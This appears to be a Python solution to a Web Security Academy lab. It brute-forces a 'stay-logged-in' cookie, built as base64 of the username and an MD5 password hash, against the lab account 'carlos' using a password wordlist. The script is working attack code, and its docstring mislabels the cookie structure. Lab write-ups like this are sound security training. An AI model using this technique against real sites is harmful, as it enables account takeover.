"""
The authentication mechanism had a stay-logged-in option which is vulnerable to bruteforce attack
when logged-in with valid users found a session cookie which was generated using the below structure
cookie = base64({password}:md5(password))

so with this information I generated session cookies with each password and was able to login
"""

import requests, base64, hashlib, sys

def generate_cookie(password):
    my_hash = hashlib.md5(password.encode("utf-8"))
    return base64.b64encode(f'carlos:{my_hash.hexdigest()}'.encode("utf-8")).decode('utf-8')


session = requests.session()
url = "https://0acf0013031f307880080dcd007000e2.web-security-academy.net/my-account"

with open('./credentials/passwords.txt') as f:
    for line in f:
        cookie = generate_cookie(line.strip())
        session.cookies['stay-logged-in'] = cookie
        response = session.get(url)
        if 'carlos' in response.text:
            print(f"[*] Login Successsful, with password {line.strip()}")
            sys.exit(0)
        else:
            print(f'Trying: {line.strip()}')

